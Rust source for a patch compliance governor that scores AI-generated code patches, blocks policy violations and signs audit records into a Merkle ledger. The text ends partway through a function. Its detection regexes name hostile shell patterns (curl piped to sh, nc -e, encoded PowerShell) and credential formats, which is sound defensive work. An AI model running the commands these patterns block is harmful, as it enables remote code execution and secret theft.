//! # Enterprise Patch Compliance & Merkle Ledger Governance (`enterprise_compliance_governor`)
//!
//! Multi-stage autonomous patch governance engine bridging `hgb-autopoietic` with
//! **Oracle Autonomous Database 23ai (`HGB_PATCH_AUDIT_LEDGER`)** and **Oracle APEX**:
//!
//! 1. **Stage 1 — Deterministic Static Security & AST Policy Evaluation**:
//!    - Runs `syn` AST inspection via `PatchStaticAnalyzer` (`cryptographic_patch_attestation`)
//!      when Rust source parses cleanly, plus deterministic regex/token checks across unified diffs.
//!    - Enforces enterprise policies mirroring `HGB_COMPLIANCE_POLICIES`:
//!      unapproved `unsafe`, raw shell/OS command injection, hardcoded credentials/private keys,
//!      banned crate imports / `transmute` / dynamic loading, excessive blast radius, and
//!      custom organizational rules.
//! 2. **Stage 2 — LLM Policy Evaluator Hook**:
//!    - Queries an external LLM policy REST endpoint (`HGB_POLICY_LLM_URL`) via async HTTP/1.1
//!      when configured, or executes a deterministic Semantic Risk Scoring Matrix producing a
//!      structured `ComplianceVerdict { approved, risk_score, policy_checks, rationale }`.
//! 3. **Stage 3 — Cryptographic Provenance Sign-Off (`ProvenanceMerkleLedger`)**:
//!    - Compliant patches are Ed25519-signed and appended into `ProvenanceMerkleLedger` with a
//!      verified BLAKE3 Merkle inclusion proof (`MerkleProof`), producing an `OracleAuditLedgerRecord`
//!      and persisting an immutable proof envelope.
//!    - Policy-violating patches are blocked from the approved provenance chain while minting an
//!      Ed25519-signed denial `OracleAuditLedgerRecord` flagging every violation in `policy_violations_json`.

use std::collections::HashSet;
use std::fs::{self, OpenOptions};
use std::io::{self, Write};
use std::path::{Path, PathBuf};
use std::sync::{Arc, RwLock};
use std::time::Duration;

use chrono::Utc;
use ed25519_dalek::SigningKey;
use regex::Regex;
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpStream;
use tokio::time::timeout;
use uuid::Uuid;

use crate::cryptographic_patch_attestation::{
    PatchStaticAnalyzer, SecurityPolicy, ViolationSeverity,
};
use crate::provenance_merkle_ledger::{
    verify_merkle_proof, AuthorIdentity, MerkleProof, PatchProvenanceRecord,
    ProvenanceLedgerError, ProvenanceMerkleLedger,
};

/// Ergonomic alias matching enterprise governance terminology.
pub type ProvenanceLedger = ProvenanceMerkleLedger;
/// Ergonomic alias for provenance payload records.
pub type PatchProvenancePayload = PatchProvenanceRecord;

pub const DEFAULT_COMPLIANCE_PROOFS_PATH: &str = ".hgb/enterprise_compliance_proofs.jsonl";

// ============================================================================
// 1. Error Types & Enumerations
// ============================================================================

#[derive(Debug, thiserror::Error)]
pub enum ComplianceGovernorError {
    #[error("I/O error: {0}")]
    Io(#[from] io::Error),

    #[error("Serialization error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("Provenance ledger error: {0}")]
    Provenance(#[from] ProvenanceLedgerError),

    #[error("Invalid organizational regex rule '{policy_code}': {reason}")]
    InvalidPolicyRegex { policy_code: String, reason: String },

    #[error("Invalid compliance state: {0}")]
    InvalidState(String),
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
pub enum ComplianceSeverity {
    Low,
    Medium,
    High,
    Critical,
}

impl ComplianceSeverity {
    pub fn as_str(&self) -> &'static str {
        match self {
            Self::Low => "LOW",
            Self::Medium => "MEDIUM",
            Self::High => "HIGH",
            Self::Critical => "CRITICAL",
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum OraclePolicyVerdict {
    Approved,
    Blocked,
    PendingReview,
    Overridden,
}

impl OraclePolicyVerdict {
    pub fn as_str(&self) -> &'static str {
        match self {
            Self::Approved => "APPROVED",
            Self::Blocked => "BLOCKED",
            Self::PendingReview => "PENDING_REVIEW",
            Self::Overridden => "OVERRIDDEN",
        }
    }
}

// ============================================================================
// 2. Policy Rules, Configuration & Submission Models
// ============================================================================

/// Configurable enterprise policy rule aligned with `HGB_COMPLIANCE_POLICIES`.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct OrganizationalPolicyRule {
    pub policy_code: String,
    pub policy_name: String,
    pub category: String,
    pub severity: ComplianceSeverity,
    pub pattern_regex: String,
    pub max_risk_penalty: f32,
    pub blocking: bool,
    pub enabled: bool,
    pub remediation_hint: String,
}

/// Configuration for `EnterpriseComplianceGovernor`.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ComplianceGovernorConfig {
    pub tenant_id: String,
    pub agent_id: String,
    pub model_name: String,
    pub max_patch_diff_lines: usize,
    pub max_files_touched: usize,
    pub min_passing_compliance_score: f32,
    pub allow_attested_unsafe: bool,
    pub banned_crates: Vec<String>,
    pub sensitive_path_keywords: Vec<String>,
    pub llm_policy_url: Option<String>,
    pub llm_bearer_token: Option<String>,
    pub llm_timeout_ms: u64,
    pub extra_rules: Vec<OrganizationalPolicyRule>,
}

impl Default for ComplianceGovernorConfig {
    fn default() -> Self {
        Self {
            tenant_id: "default".to_string(),
            agent_id: "hagibis-compliance-governor".to_string(),
            model_name: "hagibis-autopoietic-v1".to_string(),
            max_patch_diff_lines: 250,
            max_files_touched: 5,
            min_passing_compliance_score: 85.0,
            allow_attested_unsafe: true,
            banned_crates: vec![
                "libloading".to_string(),
                "dlopen".to_string(),
                "nix::sys::ptrace".to_string(),
                "winapi".to_string(),
            ],
            sensitive_path_keywords: vec![
                "auth".to_string(),
                "crypto".to_string(),
                "sandbox".to_string(),
                "seccomp".to_string(),
                "kernel".to_string(),
                "ledger".to_string(),
            ],
            llm_policy_url: None,
            llm_bearer_token: None,
            llm_timeout_ms: 2500,
            extra_rules: Vec::new(),
        }
    }
}

impl ComplianceGovernorConfig {
    /// Reads optional external LLM policy endpoint (`HGB_POLICY_LLM_URL` & `HGB_POLICY_LLM_TOKEN`).
    pub fn from_env() -> Self {
        let mut cfg = Self::default();
        cfg.llm_policy_url = std::env::var("HGB_POLICY_LLM_URL")
            .ok()
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty());
        cfg.llm_bearer_token = std::env::var("HGB_POLICY_LLM_TOKEN")
            .ok()
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty());
        cfg
    }
}

/// Incoming autonomous patch candidate submitted for enterprise governance.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PatchGovernanceSubmission {
    pub patch_id: String,
    pub tenant_id: String,
    pub agent_id: String,
    pub model_name: String,
    pub target_crate: String,
    pub target_file: String,
    pub pre_patch_source: Option<String>,
    pub patched_source: Option<String>,
    pub patch_diff: String,
    pub pre_patch_hash: String,
    pub post_patch_hash: String,
    pub files_touched_count: usize,
    pub audit_context: String,
}

impl PatchGovernanceSubmission {
    pub fn new(
        target_crate: impl Into<String>,
        target_file: impl Into<String>,
        patch_diff: impl Into<String>,
    ) -> Self {
        let diff = patch_diff.into();
        let pre_hash = blake3::hash(b"").to_hex().to_string();
        let post_hash = blake3::hash(diff.as_bytes()).to_hex().to_string();
        Self {
            patch_id: format!("patch-{}", Uuid::new_v4()),
            tenant_id: "default".to_string(),
            agent_id: "hagibis-autopoietic-agent".to_string(),
            model_name: "hagibis-slm-coder".to_string(),
            target_crate: target_crate.into(),
            target_file: target_file.into(),
            pre_patch_source: None,
            patched_source: None,
            patch_diff: diff,
            pre_patch_hash: pre_hash,
            post_patch_hash: post_hash,
            files_touched_count: 1,
            audit_context: "autonomous_self_healing".to_string(),
        }
    }

    pub fn with_sources(
        mut self,
        pre_source: impl Into<String>,
        patched_source: impl Into<String>,
    ) -> Self {
        let pre = pre_source.into();
        let post = patched_source.into();
        self.pre_patch_hash = blake3::hash(pre.as_bytes()).to_hex().to_string();
        self.post_patch_hash = blake3::hash(post.as_bytes()).to_hex().to_string();
        self.pre_patch_source = Some(pre);
        self.patched_source = Some(post);
        self
    }
}

// ============================================================================
// 3. Verdicts, Oracle Audit Payload & Immutable Compliance Proof
// ============================================================================

/// Individual deterministic or semantic policy check result.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
pub struct PolicyCheckResult {
    pub policy_code: String,
    pub policy_name: String,
    pub category: String,
    pub severity: ComplianceSeverity,
    pub passed: bool,
    pub blocking: bool,
    pub risk_penalty: f32,
    pub details: String,
    pub remediation_hint: String,
}

/// Structured verdict synthesized across Stage 1 (Static/AST) & Stage 2 (LLM/Matrix).
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
pub struct ComplianceVerdict {
    pub approved: bool,
    pub policy_verdict: OraclePolicyVerdict,
    pub risk_score: f32,
    pub compliance_score: f32,
    pub policy_checks: Vec<PolicyCheckResult>,
    pub rationale: String,
    pub evaluator_source: String,
}

/// Payload matching `HGB_PATCH_AUDIT_LEDGER` in `01_hagibis_23ai_vector_schema.sql`
/// and `/ords/.../hagibis/v1/audit-ledger/`.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
pub struct OracleAuditLedgerRecord {
    pub patch_id: String,
    pub tenant_id: String,
    pub target_crate: String,
    pub target_file: String,
    pub agent_id: String,
    pub model_name: String,
    pub pre_hash: String,
    pub post_hash: String,
    pub patch_diff: String,
    pub ed25519_sig: String,
    pub public_key_hex: String,
    pub merkle_root: String,
    pub merkle_leaf_hash: String,
    pub compliance_score: f64,
    pub policy_verdict: String,
    pub policy_violations_json: Value,
    pub llm_rationale: String,
    pub approved_by: Option<String>,
    pub created_at: String,
}

/// Immutable proof envelope persisted to `.hgb/enterprise_compliance_proofs.jsonl`.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ComplianceProofRecord {
    pub proof_id: String,
    pub patch_id: String,
    pub verdict: ComplianceVerdict,
    pub provenance_record: PatchProvenanceRecord,
    pub merkle_proof: Option<MerkleProof>,
    pub merkle_root: String,
    pub appended_to_provenance_ledger: bool,
    pub oracle_audit_record: OracleAuditLedgerRecord,
    pub proof_blake3_digest: String,
    pub created_at: String,
}

/// Complete return value of `EnterpriseComplianceGovernor::evaluate_and_govern*`.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct GovernedPatchOutcome {
    pub verdict: ComplianceVerdict,
    pub oracle_audit_record: OracleAuditLedgerRecord,
    pub compliance_proof: ComplianceProofRecord,
}

// ============================================================================
// 4. EnterpriseComplianceGovernor
// ============================================================================

/// Multi-stage Enterprise Patch Compliance & Cryptographic Provenance Governor.
pub struct EnterpriseComplianceGovernor {
    config: RwLock<ComplianceGovernorConfig>,
    provenance_ledger: Arc<ProvenanceMerkleLedger>,
    governor_signing_key: SigningKey,
    compliance_proofs_path: PathBuf,
    proof_history: RwLock<Vec<ComplianceProofRecord>>,
}

impl EnterpriseComplianceGovernor {
    /// Creates a new governor backed by a workspace `ProvenanceMerkleLedger` and proof log.
    pub fn new(workspace_root: impl AsRef<Path>, config: ComplianceGovernorConfig) -> Self {
        let ws = workspace_root.as_ref();
        let hgb_dir = if ws.ends_with(".hgb") {
            ws.to_path_buf()
        } else {
            ws.join(".hgb")
        };
        let _ = fs::create_dir_all(&hgb_dir);

        let prov_path = hgb_dir.join("provenance_ledger.jsonl");
        let proofs_path = hgb_dir.join("enterprise_compliance_proofs.jsonl");

        let (signing_key, verifying_key) = ProvenanceMerkleLedger::generate_keypair();
        let ledger_key = SigningKey::from_bytes(&signing_key.to_bytes());
        let mut ledger = ProvenanceMerkleLedger::with_keys(
            prov_path,
            Some(ledger_key),
            Some(verifying_key),
        );
        ledger.set_author_identity(&config.agent_id, &config.model_name);

        Self {
            config: RwLock::new(config),
            provenance_ledger: Arc::new(ledger),
            governor_signing_key: signing_key,
            compliance_proofs_path: proofs_path,
            proof_history: RwLock::new(Vec::new()),
        }
    }

    /// Attaches an existing shared `ProvenanceMerkleLedger` (reusing an active keypair).
    pub fn with_provenance_ledger(
        workspace_root: impl AsRef<Path>,
        config: ComplianceGovernorConfig,
        provenance_ledger: Arc<ProvenanceMerkleLedger>,
    ) -> Self {
        let ws = workspace_root.as_ref();
        let hgb_dir = if ws.ends_with(".hgb") {
            ws.to_path_buf()
        } else {
            ws.join(".hgb")
        };
        let _ = fs::create_dir_all(&hgb_dir);
        let proofs_path = hgb_dir.join("enterprise_compliance_proofs.jsonl");
        let (signing_key, _) = ProvenanceMerkleLedger::generate_keypair();

        Self {
            config: RwLock::new(config),
            provenance_ledger,
            governor_signing_key: signing_key,
            compliance_proofs_path: proofs_path,
            proof_history: RwLock::new(Vec::new()),
        }
    }

    pub fn provenance_ledger(&self) -> &Arc<ProvenanceMerkleLedger> {
        &self.provenance_ledger
    }

    /// Registers a custom organizational policy rule evaluated during Stage 1.
    pub fn add_policy_rule(
        &self,
        rule: OrganizationalPolicyRule,
    ) -> std::result::Result<(), ComplianceGovernorError> {
        if !rule.pattern_regex.is_empty() {
            Regex::new(&rule.pattern_regex).map_err(|e| ComplianceGovernorError::InvalidPolicyRegex {
                policy_code: rule.policy_code.clone(),
                reason: e.to_string(),
            })?;
        }
        let mut cfg = self.config.write().unwrap();
        cfg.extra_rules.push(rule);
        Ok(())
    }

    /// Runs the full 3-stage governance pipeline (async, enabling live LLM policy hook
    /// when `llm_policy_url` is set, with deterministic scoring matrix fallback).
    pub async fn evaluate_and_govern(
        &self,
        submission: PatchGovernanceSubmission,
    ) -> std::result::Result<GovernedPatchOutcome, ComplianceGovernorError> {
        let cfg = self.config.read().unwrap().clone();
        let (stage1_checks, base_penalty, has_blocking) =
            Self::run_deterministic_stage1(&cfg, &submission)?;

        let (llm_approved, llm_risk_override, llm_rationale, evaluator_source) =
            if let Some(ref url) = cfg.llm_policy_url {
                if url.starts_with("http://") {
                    match invoke_llm_policy_endpoint(
                        url,
                        cfg.llm_bearer_token.as_deref(),
                        &submission,
                        &stage1_checks,
                        Duration::from_millis(cfg.llm_timeout_ms.max(250)),
                    )
                    .await
                    {
                        Ok((approved, risk, rationale)) => (
                            approved,
                            Some(risk),
                            rationale,
                            "llm_endpoint+deterministic".to_string(),
                        ),
                        Err(err) => {
                            let (risk, rationale) =
                                Self::run_deterministic_risk_matrix(&cfg, &submission, base_penalty);
                            (
                                !has_blocking && (100.0 - risk) >= cfg.min_passing_compliance_score,
                                Some(risk),
                                format!(
                                    "{} (LLM policy endpoint unavailable: {}; enforced deterministic risk matrix)",
                                    rationale, err
                                ),
                                "deterministic_matrix_fallback".to_string(),
                            )
                        }
                    }
                } else {
                    let (risk, rationale) =
                        Self::run_deterministic_risk_matrix(&cfg, &submission, base_penalty);
                    (
                        !has_blocking && (100.0 - risk) >= cfg.min_passing_compliance_score,
                        Some(risk),
                        rationale,
                        "deterministic_matrix".to_string(),
                    )
                }
            } else {
                let (risk, rationale) =
                    Self::run_deterministic_risk_matrix(&cfg, &submission, base_penalty);
                (
                    !has_blocking && (100.0 - risk) >= cfg.min_passing_compliance_score,
                    Some(risk),
                    rationale,
                    "deterministic_matrix".to_string(),
                )
            };

        let verdict = Self::finalize_verdict(
            &cfg,
            stage1_checks,
            base_penalty,
            has_blocking,
            llm_approved,
            llm_risk_override,
            llm_rationale,
            evaluator_source,
        );

        self.finalize_provenance_and_oracle_record(&cfg, submission, verdict)
    }

    /// Synchronous 3-stage governance path using the deterministic Static/AST + Risk Matrix.
    pub fn evaluate_and_govern_deterministic(
        &self,
        submission: PatchGovernanceSubmission,
    ) -> std::result::Result<GovernedPatchOutcome, ComplianceGovernorError> {
        let cfg = self.config.read().unwrap().clone();
        let (stage1_checks, base_penalty, has_blocking) =
            Self::run_deterministic_stage1(&cfg, &submission)?;
        let (risk, rationale) = Self::run_deterministic_risk_matrix(&cfg, &submission, base_penalty);
        let llm_approved = !has_blocking && (100.0 - risk) >= cfg.min_passing_compliance_score;

        let verdict = Self::finalize_verdict(
            &cfg,
            stage1_checks,
            base_penalty,
            has_blocking,
            llm_approved,
            Some(risk),
            rationale,
            "deterministic_matrix".to_string(),
        );

        self.finalize_provenance_and_oracle_record(&cfg, submission, verdict)
    }

    // ------------------------------------------------------------------------
    // Stage 1: Deterministic Static Security & AST Policy Evaluation
    // ------------------------------------------------------------------------

    fn run_deterministic_stage1(
        cfg: &ComplianceGovernorConfig,
        submission: &PatchGovernanceSubmission,
    ) -> std::result::Result<(Vec<PolicyCheckResult>, f32, bool), ComplianceGovernorError> {
        let mut checks = Vec::new();
        let mut total_penalty = 0.0f32;
        let mut has_blocking = false;

        let added_code = extract_added_diff_lines(&submission.patch_diff);
        let inspection_corpus = match submission.patched_source.as_deref() {
            Some(src) if !src.trim().is_empty() => src.to_string(),
            _ => added_code.clone(),
        };

        let has_attested_unsafe_attr = cfg.allow_attested_unsafe
            && (inspection_corpus.contains("#[allow_attested_unsafe")
                || inspection_corpus.contains("#[trusted_autopoietic_primitive"));

        // 1A. AST-based analysis via PatchStaticAnalyzer (syn::parse_file) when valid Rust
        let mut sec_policy = SecurityPolicy::default();
        sec_policy.allow_unsafe = false;
        let analyzer = PatchStaticAnalyzer::new(sec_policy);

        let mut ast_unsafe_hit = false;
        let mut ast_cmd_hit = false;
        let mut ast_ffi_hit = false;
        let mut ast_details = Vec::new();

        if let Ok(violations) = analyzer.analyze_source(&inspection_corpus) {
            for v in violations {
                match v.code.as_str() {
                    "SEC001_UNAUTHORIZED_UNSAFE" => {
                        ast_unsafe_hit = true;
                        ast_details.push(format!("AST {}: {}", v.location, v.description));
                    }
                    "SEC002_FORBIDDEN_CALL" | "SEC008_BACKDOOR_PATTERN" => {
                        ast_cmd_hit = true;
                        ast_details.push(format!("AST {}: {}", v.location, v.description));
                    }
                    "SEC003_FORBIDDEN_PATH" | "SEC004_DYNAMIC_LOADING" | "SEC006_FOREIGN_EXTERN_BLOCK" => {
                        ast_ffi_hit = true;
                        ast_details.push(format!("AST {}: {}", v.location, v.description));
                    }
                    _ => {
                        if v.severity >= ViolationSeverity::High {
                            ast_details.push(format!("AST {}: {}", v.location, v.description));
                        }
                    }
                }
            }
        }

        // 1B. POL-SEC-001: Unapproved unsafe blocks / unsafe fn
        let unsafe_regex = Regex::new(r"(^|[^A-Za-z0-9_])unsafe([^A-Za-z0-9_]|$)").unwrap();
        let regex_unsafe_hit = unsafe_regex.is_match(&added_code) && !has_attested_unsafe_attr;
        let unsafe_failed = (ast_unsafe_hit && !has_attested_unsafe_attr) || regex_unsafe_hit;
        if unsafe_failed {
            total_penalty += 45.0;
            has_blocking = true;
        }
        checks.push(PolicyCheckResult {
            policy_code: "POL-SEC-001".to_string(),
            policy_name: "Forbid Unapproved Unsafe Rust Blocks".to_string(),
            category: "MEMORY_SAFETY".to_string(),
            severity: ComplianceSeverity::Critical,
            passed: !unsafe_failed,
            blocking: true,
            risk_penalty: if unsafe_failed { 45.0 } else { 0.0 },
            details: if unsafe_failed {
                if ast_details.is_empty() {
                    "Unapproved `unsafe` token detected in patch diff without #[allow_attested_unsafe]".to_string()
                } else {
                    ast_details.join("; ")
                }
            } else {
                "No unapproved unsafe blocks detected".to_string()
            },
            remediation_hint: "Rewrite using safe Rust abstractions or provide #[allow_attested_unsafe] with safety invariants.".to_string(),
        });

        // 1C. POL-SEC-002: Raw shell / OS command injection
        let cmd_regex = Regex::new(
            r"(?i)(Command::new|std::process::Command|libc::system|execve|fork\(|/bin/sh|/bin/bash|curl\s+.*\|\s*sh|nc\s+-e|powershell\s+-enc)",
        )
        .unwrap();
        let cmd_failed = ast_cmd_hit || cmd_regex.is_match(&inspection_corpus);
        if cmd_failed {
            total_penalty += 50.0;
            has_blocking = true;
        }
        checks.push(PolicyCheckResult {
            policy_code: "POL-SEC-002".to_string(),
            policy_name: "Block OS Command Injection & Shell Spawning".to_string(),
            category: "COMMAND_EXECUTION".to_string(),
            severity: ComplianceSeverity::Critical,
            passed: !cmd_failed,
            blocking: true,
            risk_penalty: if cmd_failed { 50.0 } else { 0.0 },
            details: if cmd_failed {
                "Detected forbidden process spawning or shell command execution primitive".to_string()
            } else {
                "No shell or command execution primitives detected".to_string()
            },
            remediation_hint: "Remove external shell/process calls from autonomous self-healing patches.".to_string(),
        });

        // 1D. POL-SEC-003: Hardcoded credentials & secrets
        let secret_regex = Regex::new(
            r#"(?i)(AKIA[0-9A-Z]{16}|-----BEGIN (RSA|EC|OPENSSH|PRIVATE) KEY-----|ghp_[A-Za-z0-9]{20,}|sk-[A-Za-z0-9]{20,}|(api_key|secret_key|password|private_key|bearer_token)\s*[:=]\s*"[^"]{6,}")"#,
        )
        .unwrap();
        let secret_failed = secret_regex.is_match(&inspection_corpus);
        if secret_failed {
            total_penalty += 50.0;
            has_blocking = true;
        }
        checks.push(PolicyCheckResult {
            policy_code: "POL-SEC-003".to_string(),
            policy_name: "Detect Hardcoded Credentials & Private Key Material".to_string(),
            category: "SECRETS_HYGIENE".to_string(),
            severity: ComplianceSeverity::Critical,
            passed: !secret_failed,
            blocking: true,
            risk_penalty: if secret_failed { 50.0 } else { 0.0 },
            details: if secret_failed {
                "Hardcoded credential, API token, or private key pattern matched in patch".to_string()
            } else {
                "No hardcoded credentials or private key patterns detected".to_string()
            },
            remediation_hint: "Store secrets in environment vault (`env_sentinel`) or Oracle Wallet; never embed literals.".to_string(),
        });

        // 1E. POL-SEC-004: Banned crate imports, transmute & dynamic loading
        let transmute_regex = Regex::new(r"(std::mem::transmute|mem::transmute|Library::new|dlopen)").unwrap();
        let banned_crate_hit = cfg.banned_crates.iter().find(|c| {
            let pat = format!(r"(use\s+{0}|extern\s+crate\s+{0}|{0}::)", regex::escape(c));
            Regex::new(&pat).map(|r| r.is_match(&inspection_corpus)).unwrap_or(false)
        });
        let ffi_failed = ast_ffi_hit || transmute_regex.is_match(&inspection_corpus) || banned_crate_hit.is_some();
        if ffi_failed {
            total_penalty += 35.0;
            has_blocking = true;
        }
        checks.push(PolicyCheckResult {
            policy_code: "POL-SEC-004".to_string(),
            policy_name: "Prohibit Banned Crates, Transmute & Dynamic Loading".to_string(),
            category: "SUPPLY_CHAIN".to_string(),
            severity: ComplianceSeverity::High,
            passed: !ffi_failed,
            blocking: true,
            risk_penalty: if ffi_failed { 35.0 } else { 0.0 },
            details: if let Some(crate_name) = banned_crate_hit {
                format!("Banned crate/import '{}' referenced in patch", crate_name)
            } else if ffi_failed {
                "Unapproved transmute, dynamic library loading, or foreign ABI block detected".to_string()
            } else {
                "Supply chain and type-safety invariants satisfied".to_string()
            },
            remediation_hint: "Use safe TryFrom/From conversions and approved workspace crates only.".to_string(),
        });

        // 1F. POL-ARCH-005: Excessive blast radius
        let diff_line_count = submission
            .patch_diff
            .lines()
            .filter(|l| {
                (l.starts_with('+') && !l.starts_with("+++"))
                    || (l.starts_with('-') && !l.starts_with("---"))
            })
            .count()
            .max(if submission.patch_diff.trim().is_empty() { 0 } else { submission.patch_diff.lines().count() });
        let blast_failed = diff_line_count > cfg.max_patch_diff_lines
            || submission.files_touched_count > cfg.max_files_touched;
        if blast_failed {
            total_penalty += 30.0;
            has_blocking = true;
        }
        checks.push(PolicyCheckResult {
            policy_code: "POL-ARCH-005".to_string(),
            policy_name: "Enforce Autonomous Patch Blast Radius Cap".to_string(),
            category: "CHANGE_CONTROL".to_string(),
            severity: ComplianceSeverity::High,
            passed: !blast_failed,
            blocking: true,
            risk_penalty: if blast_failed { 30.0 } else { 0.0 },
            details: format!(
                "diff_lines={} (max={}), files_touched={} (max={})",
                diff_line_count,
                cfg.max_patch_diff_lines,
                submission.files_touched_count,
                cfg.max_files_touched
            ),
            remediation_hint: "Decompose wide-surface patches into minimal atomic diff units.".to_string(),
        });

        // 1G. POL-PERF-006: Non-blocking reliability heuristic (unwrap / blocking sleep)
        let panic_regex = Regex::new(r"(\.unwrap\(\)|panic!\(|std::thread::sleep)").unwrap();
        let panic_hit = panic_regex.is_match(&added_code);
        if panic_hit {
            total_penalty += 10.0;
        }
        checks.push(PolicyCheckResult {
            policy_code: "POL-PERF-006".to_string(),
            policy_name: "Flag Unbounded Panic or Blocking Sleep in Hot Paths".to_string(),
            category: "RELIABILITY".to_string(),
            severity: ComplianceSeverity::Medium,
            passed: !panic_hit,
            blocking: false,
            risk_penalty: if panic_hit { 10.0 } else { 0.0 },
            details: if panic_hit {
                "Added code contains .unwrap(), panic!(), or std::thread::sleep".to_string()
            } else {
                "Error propagation and async non-blocking discipline clean".to_string()
            },
            remediation_hint: "Prefer Result propagation (?) and tokio::time::sleep in runtime code.".to_string(),
        });

        // 1H. Custom organizational policy rules
        for rule in &cfg.extra_rules {
            if !rule.enabled {
                continue;
            }
            let re = Regex::new(&rule.pattern_regex).map_err(|e| {
                ComplianceGovernorError::InvalidPolicyRegex {
                    policy_code: rule.policy_code.clone(),
                    reason: e.to_string(),
                }
            })?;
            let violated = re.is_match(&inspection_corpus);
            if violated {
                total_penalty += rule.max_risk_penalty;
                if rule.blocking {
                    has_blocking = true;
                }
            }
            checks.push(PolicyCheckResult {
                policy_code: rule.policy_code.clone(),
                policy_name: rule.policy_name.clone(),
                category: rule.category.clone(),
                severity: rule.severity,
                passed: !violated,
                blocking: rule.blocking,
                risk_penalty: if violated { rule.max_risk_penalty } else { 0.0 },
                details: if violated {
                    format!("Matched organizational rule pattern '{}'", rule.pattern_regex)
                } else {
                    "Passed organizational policy check".to_string()
                },
                remediation_hint: rule.remediation_hint.clone(),
            });
        }

        Ok((checks, total_penalty, has_blocking))
    }

    // ------------------------------------------------------------------------
    // Stage 2: Deterministic Semantic Risk Scoring Matrix
    // ------------------------------------------------------------------------

    fn run_deterministic_risk_matrix(
        cfg: &ComplianceGovernorConfig,
        submission: &PatchGovernanceSubmission,
        base_penalty: f32,
    ) -> (f32, String) {
        let lower_path = submission.target_file.to_lowercase();
        let is_sensitive_subsystem = cfg
            .sensitive_path_keywords
            .iter()
            .any(|kw| lower_path.contains(&kw.to_lowercase()));

        let sensitivity_surcharge = if is_sensitive_subsystem && base_penalty > 0.0 {
            5.0
        } else {
            0.0
        };

        let risk = (base_penalty + sensitivity_surcharge).clamp(0.0, 100.0);
        let rationale = format!(
            "Semantic risk matrix evaluated '{}' (sensitive_subsystem={}, base_penalty={:.1}, final_risk={:.1})",
            submission.target_file, is_sensitive_subsystem, base_penalty, risk
        );
        (risk, rationale)
    }

    #[allow(clippy::too_many_arguments)]
    fn finalize_verdict(
        cfg: &ComplianceGovernorConfig,
        checks: Vec<PolicyCheckResult>,
        base_penalty: f32,
        has_blocking: bool,
        llm_approved: bool,
        llm_risk_override: Option<f32>,
        llm_rationale: String,
        evaluator_source: String,
    ) -> ComplianceVerdict {
        let effective_risk = llm_risk_override
            .map(|r| r.max(base_penalty))
            .unwrap_or(base_penalty)
            .clamp(0.0, 100.0);
        let compliance_score = (100.0 - effective_risk).clamp(0.0, 100.0);

        let approved = !has_blocking
            && llm_approved
            && compliance_score >= cfg.min_passing_compliance_score;

        let policy_verdict = if has_blocking || !llm_approved || compliance_score < 60.0 {
            OraclePolicyVerdict::Blocked
        } else if !approved {
            OraclePolicyVerdict::PendingReview
        } else {
            OraclePolicyVerdict::Approved
        };

        ComplianceVerdict {
            approved,
            policy_verdict,
            risk_score: effective_risk,
            compliance_score,
            policy_checks: checks,
            rationale: llm_rationale,
            evaluator_source,
        }
    }

    // ------------------------------------------------------------------------
    // Stage 3: Cryptographic Provenance Sign-Off & Oracle Audit Ledger Record
    // ------------------------------------------------------------------------

    fn finalize_provenance_and_oracle_record(
        &self,
        cfg: &ComplianceGovernorConfig,
        submission: PatchGovernanceSubmission,
        verdict: ComplianceVerdict,
    ) -> std::result::Result<GovernedPatchOutcome, ComplianceGovernorError> {
        let ast_fingerprint = blake3::hash(
            format!(
                "{}:{}:{}:{:.2}",
                submission.target_crate,
                submission.target_file,
                submission.post_patch_hash,
                verdict.compliance_score
            )
            .as_bytes(),
        )
        .to_hex()
        .to_string();

        let failed_codes: Vec<String> = verdict
            .policy_checks
            .iter()
            .filter(|c| !c.passed)
            .map(|c| c.policy_code.clone())
            .collect();

        let audit_ctx = format!(
            "{} | verdict={} | compliance_score={:.2} | failed_policies=[{}]",
            submission.audit_context,
            verdict.policy_verdict.as_str(),
            verdict.compliance_score,
            failed_codes.join(",")
        );

        let now_secs = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or_default()
            .as_secs();
        let created_at = Utc::now().to_rfc3339();

        let (provenance_record, merkle_proof, merkle_root, appended_to_ledger) = if verdict.approved
        {
            let pubkey_hex = self
                .provenance_ledger
                .public_key_hex()
                .unwrap_or_else(|| hex::encode(self.governor_signing_key.verifying_key().as_bytes()));
            let mut rec = PatchProvenanceRecord {
                patch_id: submission.patch_id.clone(),
                author_identity: AuthorIdentity::new(
                    submission.agent_id.clone(),
                    submission.model_name.clone(),
                    pubkey_hex,
                    now_secs,
                ),
                target_crate: submission.target_crate.clone(),
                target_file: submission.target_file.clone(),
                pre_patch_hash: submission.pre_patch_hash.clone(),
                post_patch_hash: submission.post_patch_hash.clone(),
                patch_diff: submission.patch_diff.clone(),
                patch_ast_fingerprint: ast_fingerprint,
                audit_context: audit_ctx,
                ed25519_signature: String::new(),
            };

            let saved = match self.provenance_ledger.append_record(rec.clone()) {
                Ok(s) => s,
                Err(ProvenanceLedgerError::MissingSigningKey) => {
                    rec.sign(&self.governor_signing_key);
                    self.provenance_ledger.append_record(rec)?
                }
                Err(e) => return Err(e.into()),
            };

            let total = self.provenance_ledger.total_records();
            let leaf_index = total.saturating_sub(1);
            let proof = self.provenance_ledger.generate_merkle_proof(leaf_index)?;
            let root = self.provenance_ledger.merkle_root();

            debug_assert!(verify_merkle_proof(&proof.leaf_hash, &proof, &root));
            (saved, Some(proof), root, true)
        } else {
            // Blocked/pending patches are NOT appended into the approved ProvenanceMerkleLedger,
            // but DO receive a verifiable Ed25519-signed denial provenance record for Oracle audit.
            let pubkey_hex = hex::encode(self.governor_signing_key.verifying_key().as_bytes());
